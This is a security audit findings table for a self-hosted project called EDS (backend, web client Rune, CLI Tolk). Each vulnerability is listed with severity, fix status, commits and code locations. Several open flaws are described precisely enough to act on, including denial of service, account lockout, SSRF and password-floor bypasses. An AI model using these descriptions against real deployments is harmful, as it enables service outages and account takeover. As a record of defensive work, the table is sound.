| INPUT-6 | Low | Partly (b4007a18); rest: AUTHZ4-3 | Backend | Fix if cheap | A Member's `publicKey` is stored unvalidated | ProcessMemberManager setMemberKey, Constants.PUBLIC_KEY_PATTERN |
| INPUT-7 | Low | Partly (b4007a18, 5d3f5cd1); rest: BLACKBOX4-7 | Backend | Owner decision | Documented rule "the new account name is not `admin`" is not implemented | ProcessMemberManager.updateOwnAccountName, RESERVED_ACCOUNT_NAME |
| INPUT-8 | Info | By design | Backend | Accept | Display names can copy another Member's name | ProcessMemberManager.applyDisplayName, AbstractRequest.checkValidDisplayName |
| INPUT-9 | Info | Fixed (b4007a18) | Backend | - | Adding a pending-invitation account as Trustee (or Circle administrator) ends in HTTP 500 with an internal message | ProcessTrusteeManager.addTrustee, ProcessCircleManager create |
| INPUT-10 / R2-HTTP-9 / R5-HTTP-10 / R6-BBOX-12 | Info | Open | Backend | Owner decision | Unauthenticated disclosure of version, database engine, persistence and storage ceiling; full OpenAPI document exposed | POST /api/v1/version (VersionService), GET /api/v1/openapi.json |
| INPUT-11 | Info | Fixed (703ce1c1) | Backend | - | Default eds.cors.value is http://localhost | eds-core/.../enums/StandardSetting.java (CORS) |
| INPUT-12 / R5-FEAT-9 / R5-BBOX-9 | Info | Open | Backend | Fix if cheap | Assorted API behaviour which differs from the documentation | MemberService invalidate, ProcessMemberManager, entry update, OpenAPI texts |
| PEER-1 | Medium | Fixed (ac85980a, 040bcccc) | Backend | - | Sealed-message assembly on the peers channel is O(n) per piece and unbounded across senders: any database user can stall the channel of all stones | eds-core/.../peers/Peers.java assemble, PartialStore, PostgresPeers.hear |
| PEER-2 | Medium | Partly (2656fff0); rest: DATA4-6 | Backend | Fix if cheap | A database user can hold the advisory locks of the claims and so stop all rotations (and the sanity check) on all stones | peers/PostgresClaims.java, rotation/CircleRotations.java, peers/ClaimWatch.java |
| WEB-1 | Medium | Open | Rune | Fix if cheap | Decrypted staged files and paused downloads are not removed when the session ends by itself (expiry, 401, closed tab), only at an explicit logout | eds-quarkus/src/main/webui/src/session.ts sessionEnded, downloads.ts |
| WEB-2 | Low | Accepted (small groups: hostile Member needed) | Rune | Accept | Calendar export and re-export pass a peer's unknown iCalendar lines through unchanged (ATTACH, URL, VALARM with ACTION) | eds-quarkus/src/main/webui/src/features/calendar.ts (parseEvent, export) |
| WEB-3 | Low | Open | Rune | Accept | Session token (and the status keys of other stones) in web storage, readable by any script of the origin | eds-quarkus/src/main/webui/src/session.ts (sessionStorage eds.session) |
| WEB-4 / R2-HTTP-10 | Low | Open | Rune | Owner decision | CSP allows `connect-src https:` and has no Trusted Types or COOP, so a future XSS could exfiltrate everything | eds-quarkus/src/main/resources/application.properties (CSP header) |
| WEB-5 | Info | Fixed (90aad708) | Rune | - | `acc` of a location entry is not validated as a number | eds-quarkus/src/main/webui/src/features/location.ts isPosition |
| CLI-1 | Medium | Fixed (002936da) | Tolk | - | Tolk shows remote text unsanitised: terminal escape injection in non-interactive output, OSC 8 hyperlinks and SGR styling in the TUI | eds-cli/internal/commands/env.go say/note/fail, tui panes |
| CLI-2 | Medium | Partly (002936da, 07b4599e); rest: T2-1 | Tolk | Owner decision | Plain `http://` stone URLs to any host are accepted silently; the passphrase then crosses the network in clear | eds-cli/internal/commands/stones.go normaliseURL, secureurl, agent |
| CLI-3 | Low | Fixed (002936da, 07b4599e) | Tolk | - | The file name chosen by the server is the local file name; no control, Windows or special-name filtering | eds-cli/internal/safefile (Name, isReserved), service/rune.go |
| CLI-4 | Low | Fixed (002936da) | Tolk | - | Invitation link (token and chamber secret) is taken as a command-line argument | eds-cli/internal/commands/account.go (tolk accept) |
| CLI-5 | Low | Partly (002936da); rest: AUTHZ4-6 | Tolk | Accept | Container passphrase has no strength rule, and TOLK_KDF_ITERATIONS lowers the KDF cost in the release binary | eds-cli/internal/commands/container.go, Tolk's estimator port |
| CLI-6 | Info | Partly (002936da); rest: see details | Tolk | Accept | Tolk agent has no peer check; same-user processes get sessions and E2E account keys | eds-cli/internal/agent/agent.go, socket.go |
| CLI-7 | Info | Fixed (002936da) | Tolk | - | Downloads in Tolk are unbounded and follow the server blindly (disk fill, symlink through partial-file side files) | eds-cli/internal/client/client.go, commands/transfer.go, safefile |
| OPS-1 | Low | Fixed (703ce1c1) | Backend | - | Plain HTTP stays enabled by default even when a TLS certificate is configured; no HSTS; redirect mode follows the Host header | eds-quarkus/.../SecureTransport.java, application.properties |
| OPS-2 | Low | Accepted (small groups: operations, parked) | Ops | Accept | eds.sh and container-store.sh do not check the ownership or mode of what they use in /tmp | accessories/podman/container-store.sh, eds.sh |
| OPS-3 / R6-BBOX-13 | Low | Accepted (small groups: operations, parked) | Ops | Accept | eds.sh creates the logs directory and log files readable by other users; eds.env mode is neither set nor checked | eds.sh (logs directory), accessories/podman/logs |
| OPS-4 / R6-CRYPTO-16 / R6-BBOX-15 | Low | Accepted (small groups: operations, parked) | Ops | Accept | Container hardening is minimal (default capabilities, writable root file system, writable jar, unpinned base image, no process-level flags) | accessories/podman/Containerfile |
| OPS-5 / R2-OPS-8 / R5-BBOX-6 / R5-BBOX-7 | Low | Accepted (small groups: build tooling only) | Ops | Accept | Supply chain gaps: no Go vulnerability scan, no Maven wrapper checksum, unverified Node download, CI actions not pinned | .github/workflows/build.yml, eds-cli/go.mod, mvnw |
| OPS-6 | Low | Accepted (small groups: operations, parked) | Backend | Accept | Failed logins, locks and busy answers leave no audit trail | services/CommonService.runRequest, managers/AuthAttempts.java, LoginDelay.java |
| OPS-7 | Info | Open | Docs | Fix if cheap | Documentation versus reality | RUNNING.md |
| R2-AUTHZ-1 | High | Fixed (55baa707) | Backend | - | The login delay lets anyone lock any account out, also the Stone Administrator, on the default configuration | eds-core/.../managers/LoginDelay.java (admit); AbstractManager.java (admit, checkPassphrase) |
| R2-AUTHZ-2 | Medium | Fixed (8cc7b67c) | Backend | - | A Stone Administrator who makes an account can keep its account recovery code, which outlives the Member's own passphrase change and later takes the account | eds-core/.../managers/ProcessMemberManager.java (firstChoice); AbstractManager.java (passphrase change keeps wrapper) |
| R2-AUTHZ-3 | Medium | Fixed (4c144cec) | Backend | - | POST /masterKey/rotation accepts any account with the ADMIN role, and a Session, not only the first Stone Administrator with a passphrase | eds-core/.../managers/MasterKeyRotationManager.java (perform, verifyRequest MASTER_KEY) |
| R2-AUTHZ-4 | Low | Fixed (00ae132a) | Backend | - | Two Circle Administrators who demote each other at the same moment leave the Circle without an Administrator | eds-core/.../managers/ProcessTrusteeManager.java (alterTrustee, refuseLastAdministrator) |
| R2-AUTHZ-5 | Low | Fixed (1d088f34) | Backend | - | EDS_TEST_STONE=true opens the claim of a PostgreSQL stone (no claim code), although RUNNING.md says the flag is ignored when EDS_DB_URL is set | eds-quarkus/.../DatabaseStartup.java; eds-core/.../managers/ClaimCode.java (isTestStone) |
| R2-AUTHZ-6 / R2-CRYPTO-5 | Low | Fixed (6a6373b8) | Backend | - | An anonymous request with the Stone Administrator's name unlocks a locked stone until its passphrase check fails, and other requests are served meanwhile | eds-core/.../managers/MasterKeyManager.java (readLockedSource, processLocked: install before authenticate) |
| R2-AUTHZ-7 | Low | Partly (1d4bc290); rest: AUTHZ4-7 | Backend | Fix if cheap | Account names with no-break spaces are accepted, so a look-alike of any account can be made (INPUT-1 fix incomplete) | eds-api/.../requests/AbstractRequest.java (checkName, normalisedName, isForbiddenInName) |
| R2-CRYPTO-1 | High | Fixed (4886af52) | Backend | - | The MasterKey replacement job seals tampered, inserted or deleted settings anew and renews their manifest | eds-core/.../managers/MasterKeyRotationManager.java (rewrap SETTINGS, seal, renewManifest); SettingEntity.java |
| R2-CRYPTO-2 | Medium | Fixed (4886af52) | Backend | - | A retired MasterKey version comes back when the database says it is not retired: forged seals of the leaked old key verify again, and the job launders them | eds-core/.../entities/MasterKeyEntity.java (state unsealed); MasterKeyManager.java (loadStored, loadOthers) |
| R2-CRYPTO-3 / R2-DATA-2 | Medium | Fixed (505c7823) | Backend | - | Row seals bind other rows by internal id, but Member and Circle seals do not cover their own id: swapping row contents moves trust levels | eds-core/.../entities/MemberEntity.java, CircleEntity.java, TrusteeEntity.java (sealFields) |
| R2-CRYPTO-4 | Medium | Fixed (6a6373b8, 54f7af37) | Backend | - | The MasterKey source URL given in a MasterKey request is stored in clear in the database and shown to every administrator | eds-core/.../managers/MasterKeyManager.java (updateMasterKeySetting); SettingManager.convert |
| R2-CRYPTO-6 | Low | Fixed (6a6373b8) | Backend | - | The check for public addresses of a claimed source misses NAT64, 6to4, IPv4-compatible and reserved ranges | eds-core/.../jce/MasterKey.java (isPublic) |
| R2-CRYPTO-7 / R2-DATA-11 | Low | Fixed (4886af52) | Backend | - | A client-supplied sealed value or a peers message naming a known but unloaded MasterKey version locks the stone | eds-core/.../jce/MasterKey.java (unavailable); MediaManager.java (download token); peers/Peers.java |
| R2-CRYPTO-8 | Info | Fixed (6a6373b8) | Backend | - | Raw JCE exception text reaches the client ('Tag mismatch') | eds-core/.../jce/Crypto.java (new CryptoException(e.getMessage())), HybridKem.java |
| R2-CRYPTO-9 | Info | Fixed (4886af52) | Backend | - | The manifest of the settings is compared with String.equals | eds-core/.../model/SettingsSeal.java |
| R2-CRYPTO-10 | Info | Fixed (4886af52) | Backend | - | After the take-over the raw secret of the current MasterKey stays in memory for the life of the stone | eds-core/.../jce/MasterKey.java (nextSecret kept after flip) |
| R2-HTTP-1 | High | Partly (974b6000, 996f91e0); rest: R5-DATA-3 | Backend | Fix if cheap | One Member takes every database connection with slow content uploads, and the whole stone stops answering | eds-core/.../services/DataService.java (uploadContent, putThumbnail); ShareBean.java (StreamTransaction) |
| R2-HTTP-2 | Medium | Partly (974b6000); rest: HTTP4-4 | Backend | Fix if cheap | Slow-reading downloads still lock every other download out of the stone (AVAIL-1 fix bypassable) | eds-core/.../stream/ContentStreamer.java, WriteDeadline.java, StreamLimit.java |
| R2-HTTP-3 | Medium | Fixed (6a6373b8) | Backend | - | A locked stone can be pinned by anonymous MasterKey requests (unbounded 600,000-iteration stretch, worker threads held 10 s) | eds-core/.../managers/MasterKeyManager.java (processLocked derive, readSecretWhileLocked waitOutTheFailure) |
| R2-HTTP-4 | Low | Fixed (6a6373b8) | Backend | - | A locked stone tells anonymous clients the Stone Administrator's account name | eds-core/.../managers/MasterKeyManager.java (checkPermitted) |
| R2-HTTP-5 / R2-RUNE-3 | Low | Partly (ef6b0461, 689ffe17); rest: R5-HTTP-7 | Backend | Fix if cheap | API security headers (no-store, nosniff, CSP, X-Frame-Options) are skipped for non-normalised paths and for any request with an Upgrade header | eds-quarkus/.../ApiHeaders.java (raw path startsWith /api/v1/, any Upgrade) |
| R2-HTTP-6 | Low | Partly (5c45a011); rest: see details | Backend | Fix if cheap | Many sources holding one pre-AUTH WebSocket place each keep every real user out of the live channel | eds-core/.../socket/PreAuthSlots.java (eviction rule); SocketHub.java |
| R2-HTTP-7 / R5-BBOX-2 / R6-BBOX-3 | Low | Open | Backend | Owner decision | Readiness says 'EDS is ready' while the stone is locked | eds-core/.../EDSHealthCheck.java (settings.isReady only); RUNNING.md readiness |
| R2-HTTP-8 | Info | Fixed (3f19adff, 996f91e0) | Backend | - | A JSON body without length over HTTP/2 is read to its end after it was refused | eds-quarkus/.../BodyLimit.java; eds-core/.../services/BodyCounter.java |
| R2-DATA-1 | Medium | Fixed (4886af52) | Backend | - | Any steady writer keeps the MasterKey replacement from ever finishing | eds-core/.../rotation/MasterKeyRotationJob.java (sealWith); jce/MasterKey.java (writeVersion) |
| R2-DATA-3 | Medium | Fixed (505c7823) | Backend | - | The Stone Administrator is 'the lowest id', which is not sealed: a second ADMIN takes over | eds-core/.../managers/AbstractManager.java (stoneAdministrator); CommonDao.java (findFirstMember) |
| R2-DATA-4 | Medium | Fixed (505c7823) | Backend | - | Entry content moves between entries; ownership follows the row and authors vanish silently | EntryEntity seal (metadata_id only); eds_metadata/eds_data unsealed; FeatureManager (author null) |
| R2-DATA-5 | Medium | Fixed (00ae132a) | Backend | - | The storage ceiling is checked before the write, without a lock: parallel uploads overshoot it many times | eds-core/.../managers/StorageCeiling.java; UploadDataManager.java; ProcessDataManager.java |
| R2-DATA-6 | Medium | Fixed (00ae132a) | Backend | - | A Member removed from a Circle still writes into it for as long as an upload streams | ShareBean.uploadContent / UploadDataManager.perform (authorized once); processData copy/move |
| R2-DATA-7 | Low | Fixed (00ae132a, d106c886) | Backend | - | Authorization is checked before the Circle lock and not again after it | eds-core/.../managers/ProcessTrusteeManager.java (addTrustee, alterTrustee, removeOrLeave); FeatureManager lockCircle |
| R2-DATA-8 / R6-CRYPTO-17 | Low | Accepted | Backend | Accept | One row which fails (seal or AAD) stops the MasterKey replacement for good | eds-core/.../managers/MasterKeyRotationManager.java (rewrap, stale) |
| R2-DATA-9 | Low | Fixed (040bcccc) | Backend | - | The peers' incomplete-message store can be filled under the id of a stone which has been heard | eds-core/.../peers/Peers.java (received), PartialStore.java (begin, add) |
| R2-DATA-10 | Low | Fixed (4886af52) | Backend | - | A stone that misses the take-over for longer than the grace can write rows of a retired version | MasterKeyRotationBean GRACE_MILLIS vs MasterKeyRotationRunner watch; MasterKeyRotationManager.retire |
| R2-DATA-12 / R6-CRYPTO-14 | Info | Open | Backend | Fix if cheap | EDS_RESEAL_ON_START reseals at every start while it is set | eds-core/.../ManagementBean.java (loadMasterKey); model/RowResealer.java (requested) |
| R2-RUNE-1 | Medium | Fixed (c9d08bc1, 8cc7b67c) | Rune | - | The account recovery code which the stone issues in Rune's own flows is thrown away, survives passphrase changes, and Rune says 'nobody can recover it' | eds-quarkus/.../webui/src/session.ts (login), account.ts (acceptInvitation, changePassphrase); accept.ts |
| R2-RUNE-2 | Low | Fixed (c9d08bc1) | Rune | - | Rune derives its API address from the page path, so Rune opened at //index.html talks to the host 'api' | eds-quarkus/src/main/webui/src/backend.ts (BASE_PATH); invitation.ts |
| R2-RUNE-4 | Low | Fixed (ef6b0461) | Rune | - | A 404 under /assets/ is cached as public, immutable, max-age=31536000 | eds-quarkus/src/main/resources/application.properties (filter on /assets/.*) |
| R2-RUNE-5 | Low | Fixed (c9d08bc1, 90aad708) | Rune | - | An avatar id 'constructor', which the stone's pattern allows, is looked up on plain objects and throws in Rune's popups | eds-quarkus/.../webui/src/avatar-pictures.ts, avatars.ts; components/pane-popup.ts |
| R2-RUNE-6 | Low | Fixed (c9d08bc1) | Rune | - | Decrypted chamber names and entries are shown without the stone's name rules (bidi and other format characters) | eds-quarkus/.../webui/src/e2e/names.ts (revealName); components/files.ts, preview.ts, downloads.ts |
| R2-RUNE-7 | Low | Fixed (c9d08bc1, e2b0a6e5) | Rune | - | An invitation link stays in the browser history until it is accepted, and opening one replaces the logged-in session | eds-quarkus/.../webui/src/main.ts (hashchange); components/accept.ts; invitation.ts |
| R2-OPS-1 | Medium | Fixed (c03bbeb2, 37944d0a, ef28b7c4) | Ops | - | The trusted-proxy setting that RUNNING.md gives never matches in the container deployment, so all clients become one source and one client can block every login | RUNNING.md (EDS_TRUSTED_PROXIES); accessories/podman/stone (help proxy, settings template); eds.sh |
| R2-OPS-2 | Medium | Partly (f4b07f46); rest: OPS4-5 | Ops | Accept | eds.sh fitnesse start runs FitNesse on every interface without authentication, which allows remote command execution as the developer | eds.sh (fitnesse start: java -jar fitnesse-standalone.jar -p); RUNNING.md FitNesse section |
| R2-OPS-3 | Low | Fixed (9d98cab1) | Ops | - | stone masterkey load can't claim a fresh stone (it sends no claim code), and stone start never shows the code, but RUNNING.md tells operators to claim with it | accessories/podman/stone (loadMasterKey, doStart, env pass-on); RUNNING.md |
| R2-OPS-4 | Low | Fixed (c9d08bc1, 9d98cab1) | Tolk | - | Tolk, eds.sh and the stone script throw away the account recovery code that the stone shows only once | eds-cli/internal/client/api.go (ProcessMemberResponse); commands/stones.go, account.go; eds.sh; podman/stone |
| R2-OPS-5 | Low | Fixed (c9d08bc1) | Tolk | - | The claim code is taken from a command-line flag, where every local user can read it, and the docs recommend that flag | eds-cli/internal/commands/stones.go (--claim-code); eds.sh hints; RUNNING.md |
| R2-OPS-6 | Low | Fixed (c9d08bc1, 07b4599e) | Tolk | - | EDS_CLAIM_CODE in the environment is sent with every login to every stone | eds-cli/internal/client/client.go (New sets ClaimCode from env), api.go (LoginAs); agent.go |
| R2-OPS-7 | Low | Fixed (07b4599e) | Tolk | - | TOLK_ALLOW_HTTP=true 'for a run' stays on for the agent's lifetime, and the agent goes on sending the passphrase over plain HTTP | eds-cli/internal/secureurl/secureurl.go (envAllows); agent/spawn.go; agent.go (session) |
| R2-OPS-9 | Low | Fixed (9d98cab1) | Ops | - | The documented MasterKey replacement doesn't fit the scripts: generate refuses the new source or, with --force, destroys the current one; next source not passed | RUNNING.md (Replacing the MasterKey); eds.sh and accessories/podman/stone (masterkey generate, start) |
| R2-OPS-10 | Low | Fixed (ec10b3fb, 7e272146) | Backend | - | The stone reads a MasterKey file that other users can read, without a word | eds-core/.../jce/MasterKey.java (readFile checks only isRegularFile) |
| R2-OPS-11 | Info | Partly (9d98cab1, c9d08bc1, 9a5abdd2); rest: see details | Docs | Fix if cheap | The docs and texts disagree with the code on the claim code, the database and the MasterKey | eds-core/.../managers/ClaimCode.java (banner); podman/stone (template); RUNNING.md; release/README.txt; Tolk account.go |
| R2-OPS-12 | Info | Fixed (07b4599e) | Tolk | - | *.localhost host names count as loopback, so plain http to them is allowed without --insecure-http | eds-cli/internal/secureurl/secureurl.go (Loopback suffix .localhost) |
| R2-OPS-13 | Info | Fixed (07b4599e) | Tolk | - | Windows reserves COM¹/LPT¹ and the like, which safefile.Name lets through | eds-cli/internal/safefile/safefile.go (isReserved) |
| R2-BLACKBOX-1 | Medium | Fixed (6a6373b8) | Backend | - | SSRF and local-file oracle via POST /api/v1/masterKey url on an unlocked stone | eds-core/.../managers/MasterKeyManager.java (readRawSecret, one-argument readMasterKeySecretFromUrl); jce/MasterKey.java |
| R2-BLACKBOX-2 | Low | Fixed (6a6373b8) | Backend | - | file: MasterKey source gives the claimer a local-file existence/entropy oracle | eds-core/.../managers/MasterKeyManager.java (claim path); jce/MasterKey.java (file: read unconditionally) |
| AUTHZ3-1 | Medium | Fixed (d106c886) | Backend | - | A Circle Administrator demoted while its delete waits for the Circle lock still deletes the Circle | eds-core/.../managers/ProcessCircleManager.java (deleteCircle, stillAdministrator) |
| AUTHZ3-2 / BLACKBOX3-2 | Low | Partly (c03b7113, 469d6148); rest: AUTHZ4-7, BLACKBOX4-6 | Backend | Fix if cheap | Account names with invisible combining marks and variation selectors are accepted: pixel-identical look-alikes of any account (AUTHZ-7 fix incomplete) | eds-api/.../requests/AbstractRequest.java (isPlainAccountName, isForbiddenInName) |
| AUTHZ3-3 | Low | Fixed (73c6fde5) | Backend | - | The login delay is reset by filling its table with junk names, which the passphrase place refuses as busy after they took an entry | eds-core/.../managers/LoginDelay.java (admit, makeRoom); AbstractManager.java |
| AUTHZ3-4 | Low | Fixed (d106c886) | Backend | - | A Trustee demoted to READ keeps writing: they replace the content of their own calendar events (and any author entry) at full size | eds-core/.../managers/FeatureManager.java (changeEntry, allowed) |
| AUTHZ3-5 | Info | Fixed (69da6e0b) | Backend | - | A stone claimed through any request other than the login gives its Stone Administrator no account recovery code | eds-core/.../managers/AbstractManager.java (claimStone); ProcessMemberManager.java; MasterKeyManager.java |
| AUTHZ3-6 | Info | Fixed (5d3f5cd1) | Backend | - | PLAN.md says no account name is reserved; the code still refuses admin at a rename but lets create, invitation and claim take it | eds-core/.../managers/ProcessMemberManager.java (RESERVED_ACCOUNT_NAME); accessories/design/PLAN.md |
| AUTHZ3-7 | Info | Fixed (1f798093) | Backend | - | The MasterKey request compares the Stone Administrator's name with equalsIgnoreCase, every other place with CaseFolding | eds-core/.../managers/MasterKeyManager.java (adminName compare) |
| CRYPTO3-1 | Low | Fixed (69da6e0b) | Backend | - | A database writer retires the NEXT MasterKey version while in use: replacement ends silently, rows sealed with it fail, stone stays ready | eds-core/.../managers/MasterKeyManager.java (refreshVersions); jce/MasterKey.java (retire); rotation/MasterKeyRotationJob.java |
| CRYPTO3-2 | Low | Fixed (69da6e0b) | Backend | - | A download token holds the object key under the MasterKey: a logged token URL, the MasterKey and a database copy decrypt the object for good | eds-core/.../managers/MediaManager.java (token); webui/src/media.ts; SECURITY.md |
| CRYPTO3-3 / BLACKBOX3-1 | Low | Fixed (69da6e0b) | Backend | - | A next source which is a retired (leaked) MasterKey is accepted: a replacement can go back to the leaked secret | eds-core/.../managers/MasterKeyManager.java (acceptNext); MasterKeyRotationManager.java |
| CRYPTO3-4 | Info | Fixed (69da6e0b) | Backend | - | Copies of the raw MasterKey source are left on the heap by the locked and unlocked MasterKey request | eds-core/.../managers/MasterKeyManager.java (readSecretWhileLocked, unlockWith, processUnlocked, confirmSource) |
| HTTP3-1 | High | Fixed (996f91e0, 47019591) | Backend | - | Anonymous slow request bodies hold every worker thread, and the whole REST API stops answering | eds-quarkus/.../BodyLimit.java; eds-core/.../services/DataService.java (putThumbnail); accessories/podman/stone (nginx) |
| HTTP3-2 | Medium | Partly (3e24b752); rest: HTTP4-4 | Backend | Fix if cheap | Three Members keep every stream place with downloads they never read, renewed each minute | eds-core/.../stream/StreamLimit.java, ContentStreamer.java, RateFloor.java; DataService.java |
| HTTP3-3 / OPS3-1 | Medium | Fixed (ef28b7c4) | Backend | - | With EDS_TRUSTED_PROXIES=local every local user of the host chooses its source, and can lock a remote user out of their account | eds-core/.../source/TrustedProxies.java; accessories/podman/stone (doInit); SECURITY.md |
| HTTP3-4 | Info | Partly (67a1c5f3); rest: HTTP4-7 | Backend | Fix if cheap | The login and every other passphrase request don't tell in the contract that they answer 503 SERVICE_BUSY | eds-core/.../services/openapi/ReturnCodeCauses.java, OperationDocumenter.java; openapi.json |
| HTTP3-5 | Info | Fixed (996f91e0) | Backend | - | An HTTP/2 body without length to an endpoint which reads no body is received to its end (up to 1100 MB) | eds-quarkus/.../BodyLimit.java; eds-core/.../services/BodyCounter.java |
| DATA3-1 | Low | Partly (d106c886); rest: DATA4-1 | Backend | Fix if cheap | An upload deadlocks with the deletion of its Circle; on H2 an upload makes the deletion fail | eds-core/.../managers/UploadDataManager.java; AbstractManager.java (confirmTrustee); ProcessCircleManager.java (deleteCircle) |
| DATA3-2 / BLACKBOX3-4 | Low | Fixed (4afcf2c6) | Backend | - | A conflict (or any unexpected failure) of the upload endpoint is answered 500 by Quarkus, not with the EDS answer | eds-core/.../services/DataService.java (uploadContent cast); CommonService.java (runRequest) |
| DATA3-3 | Low | Fixed (d106c886) | Backend | - | A system Administrator who is demoted while a Circle request waits for the Circle lock still completes it | eds-core/.../managers/ProcessCircleManager.java, ProcessTrusteeManager.java (stillAdministrator) |
| RUNE3-1 | Medium | Fixed (90aad708) | Rune | - | A chat reaction named like an Object property (constructor, __proto__, toString) empties the room's chat for every Member | eds-quarkus/src/main/webui/src/chat.ts (reactionsOf); reactions.ts |
| RUNE3-2 | Medium | Fixed (90aad708, 882e9841) | Rune | - | Entries of a Member with the right kind but the wrong shape break the chat and the plans pane for everyone | eds-quarkus/src/main/webui/src/features/features.ts (decodeEntry); chat.ts; plans-pane.ts; dom.ts |
| RUNE3-3 | Low | Fixed (e2b0a6e5) | Rune | - | An opened invitation link stays in the browser's history database with its token (and a chamber's invite secret) | eds-quarkus/src/main/webui/src/invitation.ts (takeInvitationFromLocation); main.ts |
| RUNE3-4 | Low | Fixed (e2b0a6e5) | Rune | - | Joining logs you out of that account: the earlier account's session is only dropped from the tab and stays valid on the stone | eds-quarkus/src/main/webui/src/components/accept.ts; account.ts; session.ts |
| RUNE3-5 | Low | Partly (bc4f9a69); rest: AUTHZ4-8 | Rune | Fix if cheap | The account recovery code goes to the system clipboard with Copy and is never cleared; selecting it on open may fill the primary selection | eds-quarkus/src/main/webui/src/components/recovery-code-dialog.ts; keys-dialog.ts |
| RUNE3-6 | Info | Fixed (2b0b2feb) | Rune | - | The browser flows of the account recovery code were never run: the project's click test stops at its first step since c9d08bc1 | eds-quarkus/src/main/webui/scripts/click/click.ts |
| RUNE3-7 | Info | Fixed (e2b0a6e5) | Rune | - | When the login after an accepted invitation fails, the retry says the invitation is no longer valid and a chamber's invite secret is dropped | eds-quarkus/src/main/webui/src/account.ts (acceptInvitation); components/accept.ts |
| RUNE3-8 | Info | Fixed (18daae8e) | Rune | - | No client can use, remove or replace an account recovery code, while SECURITY.md and Rune's About dialog say the Member can | eds-quarkus/src/main/webui/src; eds-cli; accessories/design/SECURITY.md |
| OPS3-2 | Low | Partly (e96ce24a); rest: OPS4-5 | Ops | Accept | FitNesse's replace responder writes pages without authentication despite the secure-write marks; COMMAND_PATTERN injection survives the lock-down | eds.sh (fitnesse start); eds-testing/FitNesseRoot properties; RUNNING.md |
| OPS3-3 | Low | Fixed (7a1f7b34) | Tolk | - | TOLK_PASSPHRASE_FILE and a file: MasterKey next source are read whatever their mode, with no warning | eds-cli/internal/service/access.go (ContainerPassphrase) |
| BLACKBOX3-3 | Low | Fixed (c03b7113) | Backend | - | A display name can be empty to the eye (Hangul filler, blank Braille, CGJ), against never empty | eds-api/.../requests/AbstractRequest.java (checkValidDisplayName) |
| BLACKBOX3-5 | Low | Partly (443e12de); rest: AUTHZ4-5 | Backend | Fix if cheap | The passphrase floor counts invisible characters and lets keyboard zig-zags through | eds-core/.../jce/EntropyVerifier.java; RUNNING.md (passphrase floor) |
| BLACKBOX3-6 | Low | Fixed (1f798093, 469d6148) | Backend | - | The account name column is not sealed: a database writer shows any Member under another account name, also the Stone Administrator's | eds-core/.../model/entities/MemberEntity.java (seal); SECURITY.md |
| BLACKBOX3-7 | Low | Partly (69da6e0b); rest: BLACKBOX4-3 | Backend | Accept | The claim of a fresh stone accepts a world-readable system file (e.g. /etc/os-release) as its MasterKey source | eds-core/.../managers/MasterKeyManager.java (claim path); jce/MasterKeyFileMode.java |
| BLACKBOX3-8 | Info | Fixed (469d6148) | Backend | - | The API description still names the built-in Member admin as the Stone Administrator | eds-core/.../services/openapi/overview.md; openapi.json info.description |
| BLACKBOX3-9 | Info | Fixed (efc3fc19, 572d3580) | Backend | - | eds.cors.value takes *, null and free text without a check | eds-core/.../managers/SettingManager.java; model/Origins.java; services/OriginFilter.java |
| AUTHZ4-2 | Medium | Accepted (small groups: needs a hostile Member writing entries by hand) | Rune | Accept | A WRITE Member adds calendar entries for other people and room-wide days off: the stone checks only the kind, Rune places every entry by the people named in it | webui/src/features/calendar-kinds.ts; components/calendar-pane.ts:861-917; FeatureManager.java:389-395 |
| AUTHZ4-3 / R6-AUTHZ-5 | Low | Open (parked fix) | Backend | Fix if cheap | Invitation acceptance through any endpoint but updateMember skips all field validation: bidi/NUL display names, unchecked public keys, oversized vaults | ProcessMemberManager.java:124-130; eds-api/.../requests/ProcessMemberRequest.java:404-441 |
| AUTHZ4-4 / R6-AUTHZ-10 | Low | Open (parked fix) | Backend | Fix if cheap | A name given with a Unicode space takes a fresh turn of the login delay, then waits for the account's turn while holding a passphrase place | AbstractManager.java:251-255, 1374-1385; LoginDelay.java:299-301 |
| AUTHZ4-5 / BLACKBOX4-2 / R6-CRYPTO-13 | Medium | Open (parked fix) | Backend | Fix if cheap | The passphrase estimator is defeated by one separator between the symbols: "q w e r t y u i o p", "p a s s w o r d 1" pass the 64-bit floor | eds-core/.../jce/EntropyVerifier.java:336-448; eds-cli/internal/strength/strength.go:227-281 |
| AUTHZ4-6 / OPS4-6 | Low | Accepted (small groups: tooling only, exotic marks) | Tolk | Accept | Tolk's estimator port and the stone disagree on marks added in Unicode 16 | EntropyVerifier.java:722-737; eds-cli/internal/strength/strength.go:586-611 |
| AUTHZ4-7 / R5-AUTHZ-5 | Low | Open (parked fix) | Backend | Fix if cheap | Account names still accept combining marks which render as nothing, and unbounded alternating stacks of marks (AUTHZ3-2 fix partial) | eds-api/.../common/NameRule.java:84-91, isAccountMark |
| AUTHZ4-8 / RUNE4-3 | Low | Open (parked fix) | Rune | Fix if cheap | Rune's clearing of a copied recovery code can fail silently and wipes unrelated clipboard content | webui/src/secret-clipboard.ts clear; components/recovery-code-dialog.ts |
| AUTHZ4-9 | Low | Open (parked fix) | Tolk | Owner decision | Tolk reads a group- or world-readable TOLK_PASSPHRASE_FILE with only a warning | eds-cli/internal/service/access.go:106-137 |
| AUTHZ4-10 | Info | Open (parked fix) | Backend | Owner decision | Dense scripts (CJK) are refused below 15 code points regardless of their entropy | EntropyVerifier.java:367, 650-663 |
| CRYPTO4-2 / BLACKBOX4-11 | Info | Partly (SECURITY.md rewritten on 2026-12-03, not yet committed); rest: RUNNING.md sealed list | Docs | Fix if cheap | RUNNING.md's list of sealed columns misses the names (SECURITY.md said that display names and avatars are not sealed: fixed by the rewrite of 2026-12-03) | accessories/design/SECURITY.md (fixed); RUNNING.md:328-329 |
| CRYPTO4-3 | Info | Open (parked fix) | Backend | Fix if cheap | The login operation text still says any request with an account name and a passphrase claims a fresh stone | eds-core/.../openapi/operations/members.md:81; eds-api/.../openapi.json:8467 |
| HTTP4-1 / R6-HTTP-1 / R6-BBOX-1 | High | Open (parked fix) | Backend | Fix if cheap | One anonymous source fills the heap budget of the request bodies, and every login and JSON request of everybody else gets 503 for minutes | eds-quarkus/.../BodyReceiver.java:96-124, 243-271; BodyGate.java take |
| HTTP4-2 / NEW-8 / R5-BBOX-5 / R6-HTTP-3 / R6-BBOX-2 | High | Open (parked fix) | Backend | Fix if cheap | Behind a proxy which isn't trusted (the new default), one client keeps the 32 body places of all clients with ~3 one-byte bodies a second | BodyReceiver.java:92-96; BodyGate.java start; SourceFilter/TrustedProxies; stone Caddy template |
